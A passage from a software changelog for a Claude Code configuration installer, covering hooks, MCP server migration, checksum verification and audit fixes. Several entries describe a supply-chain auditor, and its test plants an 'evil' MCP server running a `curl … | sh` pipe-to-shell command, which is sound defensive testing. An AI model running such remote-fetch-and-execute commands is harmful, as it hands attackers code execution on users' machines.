Behavior is unchanged and was verified rather than assumed: `coerceState` cannot alter a read whose fallback is `null`, so routing these through `readState` is provably a no-op. Across a missing file, an empty file, malformed JSON, a JSON `null`, an array, a string, wrong field types, an empty object, and a path-traversal attempt, both readers still return `null` exactly as before — and a valid fingerprint still round-trips.

## [13.0.3] — 2026-07-31

The version sentinel stopped recording `installer`. It was a constant string (`"src/setup.ts"`) that the installer wrote on every run and no reader has ever consumed — surfaced by the v13.0.1 sentinel consolidation, which had to model it purely because the writer emitted it.

Sentinels already on disk keep the field and still read correctly: the schema is `z.looseObject`, so an unrecognized key passes through untouched. Nothing needs migrating.

## [13.0.2] — 2026-07-31

Two Windows path bugs shipped in v13.0.0 and turned CI red for a day. Both are the same mistake: `node:path` returns `\` on Windows, but the thing being compared against always uses `/`.

Handoffs on Windows listed `src\a.ts` in Files Modified while `git status` listed `src/a.ts`, so the two never deduped and the same file appeared twice. `toProjectRelative` now normalizes separators — its whole purpose is producing strings a reader can match against git output, and git emits forward slashes everywhere.

The post-edit typecheck hook reported nothing at all on Windows. `tsc` prints `src/lib/foo.ts` while `relative()` returned `src\lib\foo.ts`, so neither that nor the absolute path matched any diagnostic line — every edit paid for a full typecheck and printed silence. Exactly the failure the absolute-path fix already addressed once, one separator later. The forward-slash form is now matched too.

Both existing tests already asserted the right thing; they were failing on `windows-latest` and passing everywhere else.

## [13.0.1] — 2026-07-31

Nuclear review of the whole codebase (`docs/audits/nuclear-review-2026-07-31.md`, 9 findings). Seven landed; two were withdrawn after being built and found not to pay off — the audit records why so they aren't re-filed.

Six hook and script entry points stopped hand-rolling the fail-open wrapper and now call the shared `runHook()` (`freeze-guard`, `pre-edit-validate`, `pre-pr-proof`, `session-title`, `cwd-changed`, `stop-summary`). Thirteen adopters now, none hand-rolled. `cwd-changed` and `stop-summary` needed their inline bodies extracted into a `main()` first. Every explanatory comment survived, including the one recording that intentional blocks exit(2) inside `blockDecision` and never reach the catch.

The hook auditor no longer walks settings.json its own way. `audit-hooks.ts` had a hand-rolled traversal of the hooks block sitting beside `iterCommandHooks`, the function whose header says it exists to replace exactly those walks — a divergence risk in the one control that detects hook tampering. It now consumes the shared iterator, which gained `groupIndex`/`hookIndex` and a `parseHooksBlock` helper so the auditor's schema-failure finding comes from the same parse the traversal uses instead of a second one. Two real differences between the walks were reconciled rather than glossed: the auditor's command trim-and-skip-empty moved to the consumer, and `hadHooksKey` reproduces the old guard so a settings object with no `hooks` key is never validated as though it were one.

Types that were maintained by hand next to the zod schema describing the same shape now come from `z.infer` — `ReviewQueueState`, `RateLimitsCache`, `QuotaSteerState`, and `mcp.ts`'s locally re-derived `McpServer`/`McpServers` (now re-exported from `src/schemas/mcp.ts`). Nothing enforced that the interface and the schema stayed in sync, so a field added to one and not the other type-checked everywhere and dropped at runtime. `quota.ts` also lost a duplicate second copy of two schemas.

The install sentinel `~/.claude/.cc-settings-version` was modeled three ways — a zod schema in `status.ts`, manual field extraction in `version-delta.ts`, and an anonymous literal in `setup.ts`'s writer — with the two readers covering different subsets of what the writer emits while one of them claimed to be the source of truth. One schema, one reader, one writer, owned by `version-delta.ts`. Parsing is per-field `.catch(undefined)` rather than the old all-or-nothing, so one bad field no longer discards a whole sentinel; it stays loose so a file written by an older install still reads.

`CC_PARALLELMAX_THRESHOLD=0` was being silently ignored. `tool-cadence.ts` parsed it with `Number(env) || 12`, which treats a valid `0` as unset — so anyone setting it to zero to make the delegation nudge fire on every call got the default 12 instead, with no error. It now uses `intEnv()`, the shared parser that already exists in the same hooks cluster precisely to avoid this, and whose doc comment warns against the pattern it replaced.

`settings-merge.ts` documented its most correctness-sensitive invariant — how `mcpServers` avoids double-handling — by pointing at `resolveMcpServers` and `mergeSettingsWithMcpPreservation` in `mcp.ts`. Both were deleted in v12.16.0 when MCP moved to `~/.claude.json`; the comments were not. Three sites now describe the real mechanism: `installSettings` destructures `mcpServers` out before `mergeSettings` ever sees it.

`team-knowledge.ts` re-exported `NON_NOTE_FILES` so consumers "can import from team-knowledge.ts as before." Nothing does — `lint-knowledge.ts` imports it straight from `knowledge-index.ts`. Dead re-export removed.

## [13.0.0] — 2026-07-30

An automatic handoff used to lose most of what the session did. Two holes, both structural. `git status` only reports what is dirty *right now*, so a file edited early and committed an hour later left no trace — the longer the session, the more of its work vanished from the record. And the compaction summary Claude Code generates, the one structured account of intent and decisions that exists, was discarded: `post-compact.ts` never read its stdin at all, so every hook-created handoff kept a placeholder comment where its summary belonged.

Both are now closed, and the fix is deliberately split by provenance: **`compact_summary` owns intent, decisions, and rationale; a new session ledger owns paths and errors.** They are stored in separate fields and never merged, so nothing inferred is ever presented as observed.

**The session ledger** (`src/lib/session-ledger.ts`) is a bounded JSONL at `~/.claude/tmp/session-ledger/<session_id>.jsonl`, written from a `PostToolBatch` hook. That event, not `PostToolUse`, is the right seam: it fires once per batch of parallel calls, so a turn that reads six files appends six entries from one process instead of racing six appenders on one file. It records paths, tool names, and bounded/redacted error strings — nothing else. The payload hands it `tool_response` containing the full body of every file read; that field is never touched. Caps are 50 reads, 50 changes, 20 failures, 200 chars per error, 4000 lines per file (trimmed to 2000), 30 session files. Every failure mode — missing session id, unwritable directory, corrupt line — degrades to less data, never to an error.

It also refuses to guess. A `Bash` call records *nothing*, because the batch payload carries no exit code that can be trusted for it. Unknown stays unknown.

**Key Files is now the union** of `git status` and the ledger's observed changes, with dedicated `Files Modified` / `Files Read` / `Tool Failures` sections beside it. `PreCompact` and `SessionEnd` invoke `handoff.ts create --from-hook`, which reads the hook payload from stdin for `session_id` and `trigger` — stdin is read only under that flag, so a manual `handoff.ts create` at a terminal still cannot hang. `post-compact.ts` then finds the handoff matching that session id and backfills its Session Summary in both the JSON and the Markdown twin.

### Breaking

- **`post-compact.ts` no longer prints recovery instructions.** It printed a numbered list addressed to the model; that text went to a `userDisplayMessage` and could only ever be seen by the user. Anything depending on that stdout should read the handoff instead, or move to `SessionStart(source:"compact")`.
- **The PreCompact and SessionEnd hook commands changed** to `handoff.ts create --from-hook`. The old flagless form is now in `DEPRECATED_COMMAND_PATTERNS`, so re-running the installer prunes it rather than leaving both wired. A hand-written `handoff.ts create` hook of your own will be pruned on the next install; `create --summary "…"` and `create --from-hook` are untouched.
- **`PostToolBatch` is now a registered hook event.** Sessions write one ledger file per session under `~/.claude/tmp/session-ledger/`, pruned to the newest 30 at session start.

### PostCompact stdout never reached the model

Worth stating plainly, because the previous implementation assumed otherwise and the published hooks page documents neither half of this. Verified against the 2.1.220 binary, the runtime builds the payload as `{...common, hook_event_name:"PostCompact", trigger, compact_summary}` and folds each hook's stdout into a `userDisplayMessage`. The old script printed a numbered "recovery steps" list addressed to the model; that text could only ever have been seen by the user. `compact_summary` is genuinely delivered, and is what the hook now consumes.

Recovery injection moved to `SessionStart` with `source:"compact"`, whose stdout does reach the model. It emits a hard-capped 15 lines: a compaction notice, the handoff path, up to 8 changed files, the last exact tool failure, and an instruction to re-read before trusting anything remembered. It pointedly does **not** repeat the compaction summary, which is already in the new context. `session-start.ts` now reads its stdin once at the top and reuses it, rather than reading late for `session_id` alone.

Two other doc claims corrected while confirming the contracts: the batch payload's array is `tool_calls`, not `tool_uses`, and `PostToolUseFailure` carries a top-level `error` string rather than a `tool_output` wrapper.

Tests are organized by Factory's four compression probes — recall, artifact, continuation, decision — plus the robustness cases that matter here: two compaction cycles in one session, parallel batches, corrupt and partial lines, missing session ids, secret redaction, cap enforcement, old handoffs without the new fields, and an assertion that no raw tool response or file content is ever persisted. All deterministic; no LLM judge, no network, no model call.

## [12.16.4] — 2026-07-30

The install summary prints a one-line excerpt of each changelog entry it brings in, and it printed the markdown source. v12.16.3 was the first entry to open with a link, so the terminal got the raw bracket-and-URL source where the words should have been — noise plus an unclickable URL, in the one place the text has to be skimmable.

`stripInlineMarkdown()` flattens the excerpt: links and images collapse to their text, bold unwraps, inline code loses its backticks. It stops there on purpose. No `*`/`_` emphasis pass — changelog prose is full of `*.md` globs and `mcp_written`-style identifiers, and an emphasis stripper mangles those far more often than it un-italicises anything. A test pins that boundary so the next person to "finish" the stripper has to argue with it first.

A cross-model review caught the one case the first cut got wrong: the URL matcher was a flat `[^)]*`, which stops at the first `)`. A link like `[function](.../Function_(mathematics))` came out as `function)` — the inner paren ended the match and the outer one stayed behind. The matcher now allows one level of nesting. Its alternation is unambiguous — the two branches can't match the same first character — so it can't backtrack.

## [12.16.3] — 2026-07-30

Two delegation rules, both prompted by OpenAI's [ARC-AGI-3 writeup](https://openai.com/index/how-two-settings-tripled-our-arc-agi-3-scores/): the official harness dropped the model's private reasoning items after every game action, so it re-derived its understanding of the puzzle each turn. Carrying reasoning forward instead took the same model from 13.3% → 38.3% on the public set and cut output from ~2.9M to ~0.5M tokens per game. The harness was the bottleneck, not the model.

**Resume, don't respawn** (`CLAUDE-FULL.md`, Delegation rule 5). `SendMessage` resumes an agent from its transcript; a fresh `Agent` call starts cold and pays to re-derive everything the first one reasoned through. We already had this rule, but only in `skills/orchestrate/SKILL.md` and only for the narrow case of an agent that returned an incomplete section. It's now a general default in the always-loaded file, with the cold-read exception named explicitly — adversarial verification and second opinions *want* a fresh context.

**Briefings carry what was ruled out** (`agents/implementer.md` item 8, mirrored in the `CLAUDE-FULL.md` briefing paragraph). The 7-item contract carried facts — paths, the change, the verification command — and no reasoning. Facts survive a thin briefing; the thinking behind them doesn't, so the agent re-derives it and often re-walks a dead end the caller already walked. Added as advisory, deliberately not part of the blocking Briefing Gate, so it can't widen what the agent refuses.

The headline 3× does not transfer. Their loop is hundreds of short actions inside one task with reasoning discarded between each; Claude Code retains thinking within a session, so the leak surface here is only subagent spawns and compaction. The compaction half of their finding needed no change — manual `/compact` at 65%, `AGENTS.md` Post-Compaction Recovery, and `/handoff` already cover it.

## [12.16.2] — 2026-07-30

The post-edit TypeScript hook has never reported a single error. It matched `TOOL_INPUT_file_path` — which Claude Code passes as an **absolute** path — against `tsc --noEmit` output, which prints diagnostics **relative to cwd**. Every `.ts`/`.tsx` edit paid for a full-project typecheck and printed nothing.

Reproduced before fixing, on a deliberately broken file:

```
absolute path (what the hook receives) → (no output)
relative path                          → src/lib/probe.ts(1,14): error TS2322: ...
```

The existing smoke tests covered only the two no-op paths (non-TS file, empty path), so nothing ever asserted the hook emits anything for a genuinely broken file. That test now exists — it writes a real type error and asserts the diagnostic comes back.

**Typechecks are now incremental.** Once the hook produces output, the cost of producing it starts to matter. `runTsc()` reuses a `.tsbuildinfo` across runs, cached at `~/.claude/tmp/tsc-cache/<cwd-hash>.tsbuildinfo` — under `$HOME` rather than in the project, so a client repo never gets a stray build artifact showing up in `git status`. Measured through the hook on this repo: **2.06s cold → 0.72s warm.**

The cache is never allowed to fake a clean typecheck. Three ways it can be unusable all fall back to a cold run:

| Failure | Cause |
|---|---|
| unwritable `$HOME` | cache path can't be created |
| TypeScript < 5.6 | rejects `--incremental` alongside `--noEmit` |
| torn `.tsbuildinfo` | concurrent hook runs share one cache path |

The retry matcher is deliberately narrow — a tsc error line naming the cache machinery, never a user type error that happens to mention it — so a bad cache degrades to "slow" and never to "silently green".

A cross-model review caught the matcher's own version of the original bug before it shipped: `--pretty` colourises even when piped, splitting the header as `error<ESC>[0m<ESC>[90m TS2322`, so a pattern expecting `error TS####` could never fire on the pre-commit path. Escapes are stripped before matching now, and a test asserts both halves — that raw pretty output does *not* match, and that stripped output does.

Both `runTsc()` callers inherit this, so the pre-commit gate got faster too and shares the same cache.

## [12.16.1] — 2026-07-29

Closes F7 from `docs/audits/nuclear-review-2026-07-29.md` — the last open finding — **without a code change**, which is the honest outcome once it was measured.

F7 suspected `lightProfilePruneTargets()` of duplicating work `cleanOldConfig` already does. It named its own prerequisites: a full read of `wipeTasks` against `MANAGED_SKILLS`/`PROFILE_MANIFEST`, plus a light-install-over-full test. Both are now satisfied — and the second **already existed** (`tests/install-e2e.test.ts` "full → light switch"), which the filing missed.

The redundancy is real and partial. The boundary was established by deleting each category in turn and re-running that E2E, rather than by reading:

| Prune category | Deleted → E2E | Verdict |
|---|---|---|
| non-light skill dirs | passes | redundant — clean rm -rf's every `MANAGED_SKILLS` dir; light restores only `LIGHT_SKILLS` |
| `CLAUDE.md` / `AGENTS.md` | passes | redundant — both are `wipe: "recursive"` entries |
| full-only dirs (`agents`, `profiles`, `rules`, `docs`) | **fails** | load-bearing — clean only glob-wipes `*.md` *inside* them |

The E2E was separately confirmed to have teeth (emptying the load-bearing category fails it on `rules`), so those passes mean something.

**Kept as-is, deliberately.** Two of three categories are no-ops, but they are the price of a self-contained contract: the function answers "the complete full-minus-light footprint", a question with a checkable answer. Narrowing it to the load-bearing third would trade that for an implicit dependency on `cleanOldConfig`'s internals — light correctness would rest silently on its `MANAGED_SKILLS` loop continuing to wipe *all* managed skills rather than only those about to be re-copied. Incident H7 was exactly that class of cross-list coupling. Measured cost of keeping them: ~40 force-removes of absent paths, in parallel.

Two real changes fell out of the investigation. The overlap table is now a comment on `lightProfilePruneTargets` so the next audit doesn't re-derive it and nobody removes the belt-and-braces without seeing why it exists. And the E2E gained a missing `docs` assertion: `docs` sits in the load-bearing category but was never asserted gone, so a regression there would have shipped silently. That assertion was verified to fail when `docs` is dropped from the prune.

All 7 findings from the 2026-07-29 audit are now closed.

## [12.16.0] — 2026-07-29

**MCP servers now install to `~/.claude.json` only.** Fixes F6 from `docs/audits/nuclear-review-2026-07-29.md`, which was filed PLAUSIBLE because its remedy depended on a fact nobody had established. Establishing that fact was most of the work.

**The measurement.** Claude Code does not read `mcpServers` from `settings.json` at user scope. Three controlled conditions against the real binary in a throwaway `HOME`:

| Condition | Result |
|---|---|
| Server in `settings.json` only (`~/.claude.json` present) | **does not appear** in `claude mcp list` |
| Server in `~/.claude.json` only | appears |
| Server in `settings.json`, `~/.claude.json` present without the key | **"No MCP servers configured"** — not even a fallback |

Corroborated independently by the official docs' configuration-locations table, which lists MCP storage as `~/.claude.json` / `.mcp.json` and never `settings.json`. So the copy cc-settings wrote there was not a redundant-but-working second source — it was dead configuration.

The clinching detail, found while scoping: `setup.ts` deliberately fed the same resolved `teamMcp` into both writers so they "never disagree about which engine backs the `tldr` server (H9)". An entire past defect class existed only to keep the inert copy in sync with the real one.

**What was deleted — 214 lines of `mcp.ts`.** `mergeSettingsWithMcpPreservation` (the thin wrapper), `resolveMcpServers`, `findUserOnlyServers`, `promptPreserveUserServers`, `divergingFields`, and the `CC_WIPE_CUSTOM_MCP=1` override. `mergeSettings` loses its fifth `resolvedMcpServers` parameter and the settings merger no longer has an MCP-shaped hole in its strategy table.

Removing an interactive data-protection prompt demands proof it protected nothing, so: `installMcpToClaudeJson` merges `{ ...teamMcp, ...effectiveCurrentMcp }`, spreading existing entries last, so user-only servers in `~/.claude.json` survive **by construction**. The prompt only ever guarded the file Claude Code never read. No protection was lost — that is now invariant #3 in the module header rather than an implicit property.

**One-time migration.** `pruneSettingsMcpServers` removes the block prior installs left in `settings.json`, scoped to entries cc-settings itself wrote — matched against what we ship now *or* what the `mcp_written` sentinel records a previous install wrote (so a prior engine's `tldr` shape is recognized too). Anything the user added by hand stays, even though it is equally inert there; the `mcpServers` key is dropped entirely when the prune empties it. Idempotent.

Verified end-to-end against a fake `HOME` seeded with the real pre-v12.16.0 state (the exact composed block plus a hand-added server): **4 inert entries removed**, the hand-added server and an unrelated `model: "opus"` preserved, and all four servers still resolving through `claude mcp list` from `~/.claude.json`. A fresh install leaves no `mcpServers` key in `settings.json` at all.

**Docs corrected where they taught the wrong model.** The configuration-locations table implied `settings.json` = team MCP and `~/.claude.json` = personal; the section heading "Team-Shared MCP Servers (in `settings.json`)" said it outright. Both now state that every user-scope server lives in `~/.claude.json`, that team servers are *authored* in `config/20-mcp.json` and *installed* there, and that a hand-placed `settings.json` block has no effect. The `mcpServers` row in the key table keeps its entry — the schema must still accept the key because the composed fragment carries it — with the no-effect caveat attached.

**Codex's cross-model review of this diff caught a security regression the change itself introduced, plus four smaller defects.** All five are fixed here; the first is the reason cross-model review on a diff like this is not optional.

- **`bun run audit:hooks` had stopped seeing MCP servers entirely.** The supply-chain auditor scans `mcpServers` command/args against the same malware-signature bank it uses for hooks (H12), but it reads only `~/.claude/settings.json`. Moving the definitions to `~/.claude.json` moved them *out of the auditor's view* — a malicious MCP command would have passed the audit clean while still executing at every session start. `auditSettingsFile` now scans both files, with the MCP-bearing one being the important half. Its new `claudeJsonPath` parameter is explicit rather than derived from a host constant, so an auditor handed a fixture directory cannot silently scan the real file — the F3 lesson applied preemptively. Two regression tests: a `curl … | sh` MCP command is flagged, and an absent or corrupt `~/.claude.json` degrades to "nothing to scan" instead of failing the hooks audit.
- **A malformed legacy entry could abort the installer.** The prune passed raw entries to `isStaleCcOutput`, whose `isStdioServer` does `"command" in entry` — which throws on a string or number. A single junk entry in a parseable `settings.json` would have taken down the whole install. Non-object entries are now skipped and kept. Verified end-to-end with a `"legacy-garbage": "not-an-object"` entry in the seed.
- **Retired managed servers could never be pruned.** Ownership was only checked when the name still existed in the current `teamMcp`, so a server cc-settings stopped shipping kept its inert block forever — and the evidence vanished on the next sentinel write. The prune now also matches directly against `mcp_written` when there is no current team entry.
- **The changelog claimed a parameter removal that had not happened.** `mergeSettings` still carried its fifth `resolvedMcpServers` argument and two live injection branches that wrote `mcpServers` into `settings.json` — directly contradicting the single-destination contract this release announces. Now actually removed.
- **`skill-prereqs` counted inert entries as configured**, which could silence a "prerequisite missing" warning for a server Claude Code cannot load. It now reads `~/.claude.json` only, and its parameter was renamed from `claudeDir` to `claudeJsonPath` because the old one read settings.json from the fixture *and* `~/.claude.json` from the real host — the same mixed-source defect as F3, found while fixing F6.

**A second Codex pass caught that two of those five fixes had not actually landed, and found a worse version of the security gap.** Worth recording plainly, because the failure mode was mine:

- **Two "fixes" were never applied.** The malformed-entry guard and the retired-server prune were written as scripted string replacements that silently failed to match — `lint:fix` had reformatted the target line first. I then reported them as fixed. The e2e test that appeared to confirm the crash fix used the key `legacy-garbage`, which short-circuits in `isStaleCcOutput` before the throwing line; only an **engine-managed** name (`tldr`) reaches it. Both are now applied via verified edits, with a regression test that uses `tldr` specifically and an e2e run seeded with `"tldr": "not-an-object"` (install completes, junk entry preserved, the other three pruned).
- **The auditor gap was worse than first fixed.** Scanning `~/.claude.json` was added *after* two early returns — absent `settings.json` and malformed `settings.json` — so in either of those ordinary states `audit:hooks` still reported clean with a malicious MCP server armed. The scan now runs first, independently, and its findings survive both early returns. Verified against the real CLI in a seeded `HOME`: a planted `curl … | sh` MCP server is reported as `[mcpServers] evil (in ~/.claude.json)` with exit 1.
- **`claudeJsonPath` still defaulted to the host file** even when a fixture `claudeDir` was supplied — F3's mixed-source defect, reintroduced by my own fix for it. It now derives from `dirname(claudeDir)`, which matches production exactly (`~/.claude` → `~/.claude.json`).
- **Findings carried no source attribution**, so a `~/.claude.json` finding was printed alongside remediation telling the reader to back up `settings.json`. `EnvMcpFinding` gained a `source` field; the report prints it and the remediation names the right file per finding.
- **Two `skill-prereqs` tests still passed a directory** to a function that now takes an exact file path, so their missing-file and malformed-JSON branches tested nothing. Rewritten — and now genuinely hermetic, where the old version carried a comment conceding it could not isolate `~/.claude.json`.

**A third pass found the reporting layer still swallowing the finding.** `formatAuditReport` short-circuited on `!result.exists` with "nothing to audit", so with no `settings.json` the CLI exited 1 while naming neither the malicious server nor any remediation — collected, then discarded at the last step. The env/MCP section is now a shared renderer used by both paths, and the short-circuit requires the other file to be clean too. Verified with the real CLI against a `HOME` with no `settings.json` at all: the `evil` server is named, attributed to `~/.claude.json`, exit 1. Same pass also fixed a CLI audit of a custom `--path` reading the *host's* `~/.claude.json` (now resolved relative to the audited install), and two user-facing docs still describing MCP as merged into `settings.json`.

**A fourth pass tightened what the migration is allowed to delete.** The prune treated "matches what we ship" as proof of ownership, so an entry a user had copied from ours and annotated with their own `_comment` was silently removed — annotations are functionally irrelevant, so `functionalKey` called it ours. That contradicted the function's own stated promise to leave hand-added content alone. Ownership is now two-tier: **recorded** (matches `mcp_written` — fact, annotation-blind) prunes freely; **inferred** (shape only, for a pre-v12.12.0 sentinel with no record) additionally requires the annotations to match. Verified end-to-end: a user-annotated `figma` entry survives while the other three are pruned. Same pass made `EnvMcpFinding.source` the resolved path rather than a hard-coded label (so a staging-install audit names staging files), gave the absent-`settings.json` branch the summary and remediation footer it was skipping, and pinned `claudeJsonPath` inside the sandbox in twelve pre-existing tests that my sibling-path derivation had made host- and concurrency-dependent.

Test suite: 1032 → 1017. ~24 tests went away with the code they covered; 17 were added (prune behavior including the malformed-engine-entry and retired-server paths, the auditor's `~/.claude.json` coverage across absent/malformed/corrupt settings, the inert-block prereq contract, and the module's "unparseable JSON aborts loudly" invariant — whose only coverage had lived inside the deleted settings.json suites, a gap surfaced by an unused-import warning after the deletion).

## [12.15.2] — 2026-07-29

Fixes F3 and F4 from `docs/audits/nuclear-review-2026-07-29.md`. One of them turned out to be substantially mis-measured; the correction is the more useful half of this entry.

**F3 — `gatherStatus` honored its `claudeDir` for some reads and silently ignored it for others.** It took a `claudeDir` parameter, used it for the sentinel, git drift, skills, and `settings.json`, then read `~/.claude.json` from the module-level `CLAUDE_JSON_PATH`, the launchd plist from the real `$HOME`, and `auto-update-last-run.json` from the real `~/.claude/tmp`. A caller passing a fixture directory got a mix of fixture and host state.

The tests conceded this in a comment rather than covering it — *"this can only assert shape, not tmp-fixture-scoped values"* — and one test named `"MCP server in claudeJson → appears in mcp.servers"` asserted only that the field was an array, never placing a server or checking for one.

`gatherStatus(sourceDir, claudeDir, version)` now takes `gatherStatus(sourceDir, paths: InstallPaths, version)`. `InstallPaths` (new, in `platform.ts`) bundles `claudeDir`, `claudeJsonPath`, and `homeDir` so partial overriding is impossible — the previous shape's whole failure mode was supplying one path and getting host defaults for the rest. `~/.claude.json` is a *sibling* of `~/.claude`, not a child, which is why it can't be derived from `claudeDir` alone and why the bundle needs `homeDir` too. `readState` gained an optional `tmpDir` (defaulting to the real one, which is what all ~20 hook callers want), matching the `homeDir = homedir()` injection style already used by `autoUpdateStatus` and `pinnedToolPath`.

Four tests now assert fixture-scoped **values** where they previously asserted shape: plist absent ⇒ `plistPresent: false`, `lastRun` read from the fixture's `tmp/`, MCP servers read from the fixture's `.claude.json`, and an absent `.claude.json` ⇒ empty list rather than the host's servers. All four were confirmed to **fail** against the previous implementation — this machine has a real plist, a real `auto-update-last-run.json`, and a populated `~/.claude.json`, so each assertion is genuinely falsifiable rather than vacuously true.

**F4 — the finding as filed was wrong, and the correction matters more than the fix.** It reported `docs/settings-reference.md` as documenting "35 of 108 schema keys." That counted `###` prose headings and missed the `## Complete settings.json key reference` table in the same file: a 106-row inventory with type, class, and description columns. Measured properly — **108 schema root keys, 106 rows, zero phantom rows** — the gap was two keys (`advisorModel`, `respondToBashCommands`), not seventy-three.

Both models reported the inflated number (Codex said 37 of 108) because both counted headings. Two models agreeing is not two models having measured the right thing, and that is the durable lesson here.

What survived is smaller and different in kind: a hand-maintained table with nothing to catch divergence from the schema. Two keys had already drifted and nothing would have reported a third. So: the two rows added, the "~104 documented keys" claim replaced with what is now enforced, the 108 rows sorted by codepoint so a new key has exactly one slot (6 rows moved, no content changed), and `tests/docs-settings-keys.test.ts` asserting parity in **both** directions plus no-duplicates and sortedness. Verified to fail on an omitted row and on an invented one.

Full generation from the zod schema — the audit's original fix and Codex's recommendation — was **rejected**: it would trade hand-written Class and Description columns ("which tier is this", "what breaks if you set it") for zod type names. The table stays hand-written; the test makes "complete" true by construction rather than by assertion.

Suite: 1026 → 1032 tests, 0 fail. Typecheck, biome, skill lint clean.

## [12.15.1] — 2026-07-29

Fixes F1 and F2 from `docs/audits/nuclear-review-2026-07-29.md`. No behavior change on any success path; one behavior change on a failure path, noted below.

**F1 — the checksum boundary existed twice; now it exists once.** `ensurePinnedEngine` (`engine-pin.ts`) and `ensurePinnedTool` (`pinned-tools.ts`) had each implemented the same state machine: platform-key lookup → temp path → `fetch` → HTTP/network fail-soft → write → hash → **mismatch: remove and throw**. New `src/lib/download-verify.ts` owns it; the two callers now differ only in what they do with the verified bytes — `rename` + pin record for a bare binary, `tar -xf` + lift one file out for an archive. `engine-pin.ts` drops 82 lines to gain 0 new concepts.

The concrete drift this closes: the SLSA/sigstore provenance gate was stubbed on the **engine** path only. A real implementation would have shipped verified engines and left the tool path — a ~55MB third-party Rust binary pulled from a GitHub release — unverified, with nothing failing or warning to say so. The gate now lives in the shared primitive and covers both, so it graduates once for both.

`platformKey()` moved from `engine-pin.ts` to `platform.ts`, beside `platform`/`arch` whose own comment already scoped them to "checksum-key lookups, download-URL templating". This was forced rather than cosmetic: the primitive needs a platform string for its error message, and importing it from `engine-pin.ts` — which imports the primitive back — would have been a runtime import cycle. Re-exporting from the old location was rejected as exactly the thin wrapper this audit flags; the three importers were repointed instead.

**F2 — `PinnedToolDescriptor` was generic in shape and single-purpose in fact.** `ensurePinnedTool` hardcoded `tldr-cli-${triple}/` as the archive's inner directory while the descriptor advertised five configurable fields and no way to express it. A second tool with any other layout would download, checksum, and untar successfully, then fail soft with "expected binary missing from archive" — pointing at upstream packaging for what was really a missing field.

`archiveBinPath` is now a descriptor field taking the same literal `<TRIPLE>` token as `urlTemplate` (`"tldr-cli-<TRIPLE>/tldr"`), both expanded through one `expandTriple` helper so they cannot diverge. **Failure-path change:** when the descriptor disagrees with the archive, the warning now names the field — `"<path> missing from archive — tool not installed (check the descriptor's archiveBinPath)"` — instead of implying a broken asset. Three tests added: the descriptor's own shape, a `bin/tldr` layout installing correctly (proving the generality is real, not decorative), and a wrong `archiveBinPath` failing soft with nothing installed.

**What was deliberately NOT changed.** The audit noted that tool installs anchor their reuse check to an on-disk `.sha256` sidecar while engine installs anchor to an in-source constant, so engines self-heal from binary tampering and tools cannot. Closing that requires pinning the *extracted binary's* sha256 per platform, which requires downloading all four release archives to obtain those digests — checksums cannot be invented, and pinning only the current platform would make the tool uninstallable elsewhere. The asymmetry is instead stated plainly in the module header, which previously claimed to "mirror engine-pin.ts's security discipline" without qualification. It remains outside the documented threat model (`SECURITY.md`: "a targeted attacker with full user-privilege write access") and gated behind opt-in `CC_PINNED_TOOLS`.

**Two hardenings from Codex's cross-model review of this diff**, both cases where the new code didn't honor a contract it had just written down:

- `download-verify.ts` claimed "every failure path either wrote nothing or removes what it wrote," but only cleaned up on the two explicit rejections. A partial `writeFile` or an unexpected throw from hashing would have left an unverified temp file on disk. The temp lifecycle is now a `try`/`finally` with ownership transferring to the caller only on the success return, which also removes the two hand-written `rm` calls.
- `pinned-tools.ts` now requires the extracted path to resolve *beneath* the staging dir and to be a **regular file**. Codex framed this as traversal/symlink exposure; the sharper reason is internal inconsistency — `tldrCodePath()` already refuses to hand back a symlinked binary on the read path, because a symlink redirects execution somewhere unpinned, so an install path that happily renames a symlink into place made that guard decorative. Descriptors are in-source rather than user or remote input, so this is defense in depth, not a reachable hole.

  Containment is checked with `realpath`, not `startsWith` on a joined path. A lexical test passes `bin/tldr` when the archive contains `bin -> /outside`, because `lstat` only spares the *final* component from symlink resolution; `realpath` collapses every component, so an intermediate link lands outside the root and is rejected. Codex caught this on the second pass, after the first-pass fix used the lexical form.

- A second `rm`-on-failure gap, symmetric to the first: `ensurePinnedEngine` took ownership of the verified temp file and would have leaked one per attempt if `rename`/`chmod` threw. `pinned-tools.ts` already had the equivalent guard around its extract step.

Failure modes are now individually covered: escaped path, non-regular file, and layout mismatch each fail soft with their own message. The escape test plants a real file outside the staging root and asserts it is neither moved nor consumed — an earlier version of it passed for the wrong reason, resolving to a nonexistent path and exercising the "missing from archive" branch instead of the containment branch.

Suite: 1021 → 1026 tests, 0 fail. Typecheck, biome, and skill lint clean.

## [12.15.0] — 2026-07-29

Every plan now opens with a **Functional DAG** — the recipe-table form from *Cooking for Engineers*: inputs down the left, operations merging rightward, exactly one terminal node.

The problem it fixes: a bulleted plan hides the two things a plan exists to answer — what must finish before a step can start, and what can run at the same time. Both were being reconstructed by hand as a "Dependencies:" line per task and a separately-maintained batch list, which drift from each other the moment the plan changes.

**New — `docs/functional-dag.md`.** The spec: required brace form with a worked example (connector columns verified aligned), authoring rules, five validity checks, and the derivation of parallel batches from the diagram's columns.

The validity checks are the substance — each failure is a plan bug, not a drawing bug:

- an input row no consumer touches = orphan work, or a missing step
- two terminal nodes = two plans, split them
- a line re-entering a node to its left = not a plan, split the node into before/after
- an operation whose label isn't verifiable = a step that can't be estimated
- no join with 2+ inputs = nothing is parallelizable, and the plan should say so rather than imply batches that don't exist

**Columns are topological levels**, so `## Execution Plan` batches are *read off* the DAG rather than maintained beside it. `docs/parallel-batch-detection.md` (Kahn's level detection, used by maestro) is now cross-linked as the machine form of the same graph, for plans too large to eyeball.

**Escape hatch, deliberately narrow.** The brace form requires contiguous vertical spans, so it cannot draw a node feeding two operations far apart in the ordering — that case, and graphs past ~12 inputs, use `flowchart LR` with identical semantics. Reach for it because the graph needs it, not because the ASCII was fiddly. A boxed-grid variant (image-faithful, denser) is offered for ≤ 6 inputs.

Wired into: `AGENTS.md` ("Every Plan Opens With a Functional DAG" — so Codex/Cursor inherit it too), `agents/planner.md` (RETURNS, core behavior, workflow step 5), `skills/plan-feature` (Phase 5 + the final PRD template), `skills/build` (Phase 2), `skills/orchestrate` (Phase 1 — fan-out piles are the DAG's columns), and `skills/plan-ceo-review`, where a plan arriving *without* a DAG is itself a finding: draw it, then report what the missing joins were hiding.

Scoped to plans. Reviews, audits, retros, and handoffs are unaffected — a handoff may quote the DAG it was working through, but doesn't invent one.

Three ambiguities Codex caught in cross-model review of the first draft, all fixed before landing:

